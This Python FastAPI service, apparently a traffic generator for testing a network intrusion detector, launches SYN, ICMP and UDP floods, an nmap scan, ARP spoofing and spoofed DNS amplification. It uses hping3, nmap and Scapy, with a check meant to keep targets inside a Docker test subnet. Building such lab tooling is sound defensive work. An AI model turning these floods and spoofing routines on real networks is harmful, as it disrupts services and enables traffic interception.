"""Sandboxed attack simulator supporting hping3, nmap, and Scapy scripts."""

from __future__ import annotations

import ipaddress
import logging
import os
import shutil
import subprocess
import threading
import time
from typing import Literal

from fastapi import FastAPI, HTTPException
from pydantic import BaseModel, Field
from scapy.all import ARP, DNS, DNSQR, DNSRR, Ether, ICMP, IP, Raw, TCP, UDP, sendp  # type: ignore

logger = logging.getLogger(__name__)

ALLOWED_SUBNET = ipaddress.ip_network(os.getenv("ALLOWED_SUBNET", "172.28.0.0/16"))
DEFAULT_TARGET = os.getenv("VICTIM_IP", "172.28.0.20")
DEFAULT_SRC = os.getenv("ATTACKER_IP", "172.28.0.10")

AttackKind = Literal[
    "syn_flood",
    "port_scan",
    "icmp_flood",
    "udp_flood",
    "arp_spoofing",
    "dns_amplification",
]

app = FastAPI(title="NetSentinel Attack Simulator", version="1.0.0")


class AttackRequest(BaseModel):
    attack_type: AttackKind
    target_ip: str = Field(default=DEFAULT_TARGET)
    duration_sec: float = Field(default=3.0, ge=0.5, le=15.0)
    packet_count: int = Field(default=120, ge=10, le=5000)


def validate_sandbox_target(target_ip: str) -> str:
    """Ensure simulated attacks never leave the isolated Docker bridge subnet."""
    addr = ipaddress.ip_address(target_ip.strip())
    if addr not in ALLOWED_SUBNET and not addr.is_loopback:
        raise HTTPException(
            status_code=403,
            detail=f"Target {target_ip} is outside sandboxed subnet {ALLOWED_SUBNET}",
        )
    return str(addr)


def build_attack_frames(
    attack_type: AttackKind,
    src_ip: str = DEFAULT_SRC,
    target_ip: str = DEFAULT_TARGET,
    count: int = 100,
) -> list[bytes]:
    """Build raw Ethernet frames for any of the 6 attack types using Scapy."""
    frames: list[bytes] = []
    src_mac = "02:42:ac:1c:00:0a"
    dst_mac = "02:42:ac:1c:00:14"

    if attack_type == "syn_flood":
        for i in range(count):
            pkt = (
                Ether(src=src_mac, dst=dst_mac)
                / IP(src=src_ip, dst=target_ip)
                / TCP(sport=30000 + (i % 20000), dport=80, flags="S", seq=1000 + i)
            )
            frames.append(bytes(pkt))
    elif attack_type == "port_scan":
        ports = list(range(20, 20 + max(count, 30)))
        for p in ports[:count]:
            pkt = (
                Ether(src=src_mac, dst=dst_mac)
                / IP(src=src_ip, dst=target_ip)
                / TCP(sport=54321, dport=p, flags="S")
            )
            frames.append(bytes(pkt))
    elif attack_type == "icmp_flood":
        for i in range(count):
            pkt = (
                Ether(src=src_mac, dst=dst_mac)
                / IP(src=src_ip, dst=target_ip)
                / ICMP(type=8, code=0, id=0x1337, seq=i)
                / Raw(load=b"A" * 64)
            )
            frames.append(bytes(pkt))
    elif attack_type == "udp_flood":
        for i in range(count):
            pkt = (
                Ether(src=src_mac, dst=dst_mac)
                / IP(src=src_ip, dst=target_ip)
                / UDP(sport=40000 + (i % 1000), dport=9000)
                / Raw(load=b"U" * 256)
            )
            frames.append(bytes(pkt))
    elif attack_type == "arp_spoofing":
        # First legitimate ARP binding for a host IP (not the bridge gateway), then spoofed MAC
        legit = Ether(src="02:42:ac:1c:00:19", dst=dst_mac) / ARP(
            op=2, hwsrc="02:42:ac:1c:00:19", psrc="172.28.0.25", pdst=target_ip
        )
        frames.append(bytes(legit))
        for _ in range(max(3, min(count, 10))):
            spoof = Ether(src=src_mac, dst=dst_mac) / ARP(
                op=2, hwsrc=src_mac, psrc="172.28.0.25", pdst=target_ip
            )
            frames.append(bytes(spoof))
    elif attack_type == "dns_amplification":
        for i in range(max(5, min(count, 40))):
            query = (
                Ether(src=dst_mac, dst=src_mac)
                / IP(src=target_ip, dst=src_ip)
                / UDP(sport=50000 + i, dport=53)
                / DNS(id=0x1000 + i, qr=0, qd=DNSQR(qname="isc.org", qtype=255))
            )
            resp = (
                Ether(src=src_mac, dst=dst_mac)
                / IP(src=src_ip, dst=target_ip)
                / UDP(sport=53, dport=50000 + i)
                / DNS(
                    id=0x1000 + i,
                    qr=1,
                    qd=DNSQR(qname="isc.org", qtype=255),
                    an=DNSRR(rrname="isc.org", type="TXT", rdata="Z" * 600),
                )
            )
            frames.append(bytes(query))
            frames.append(bytes(resp))

    return frames


def _run_live_attack(req: AttackRequest) -> None:
    target = validate_sandbox_target(req.target_ip)
    if req.attack_type == "syn_flood" and shutil.which("hping3"):
        subprocess.run(
            ["timeout", str(req.duration_sec), "hping3", "-S", "-p", "80", "--fast", target],
            check=False,
            capture_output=True,
        )
        return
    if req.attack_type == "port_scan" and shutil.which("nmap"):
        subprocess.run(
            ["nmap", "-sS", "-T4", "-p", "1-120", target],
            check=False,
            capture_output=True,
        )
        return
    if req.attack_type == "icmp_flood" and shutil.which("hping3"):
        subprocess.run(
            ["timeout", str(req.duration_sec), "hping3", "-1", "--fast", target],
            check=False,
            capture_output=True,
        )
        return
    if req.attack_type == "udp_flood" and shutil.which("hping3"):
        subprocess.run(
            ["timeout", str(req.duration_sec), "hping3", "-2", "-p", "9000", "--fast", target],
            check=False,
            capture_output=True,
        )
        return

    # Scapy fallback (ARP spoofing, DNS amplification, or when hping3/nmap unavailable)
    frames = build_attack_frames(req.attack_type, target_ip=target, count=req.packet_count)
    for raw in frames:
        sendp(raw, verbose=False)
        time.sleep(0.002)


@app.get("/health")
def health() -> dict:
    return {"status": "ok", "allowed_subnet": str(ALLOWED_SUBNET)}


@app.post("/attack")
def launch_attack(req: AttackRequest) -> dict:
    target = validate_sandbox_target(req.target_ip)
    thread = threading.Thread(target=_run_live_attack, args=(req,), daemon=True)
    thread.start()
    return {
        "status": "launched",
        "attack_type": req.attack_type,
        "target_ip": target,
        "duration_sec": req.duration_sec,
    }
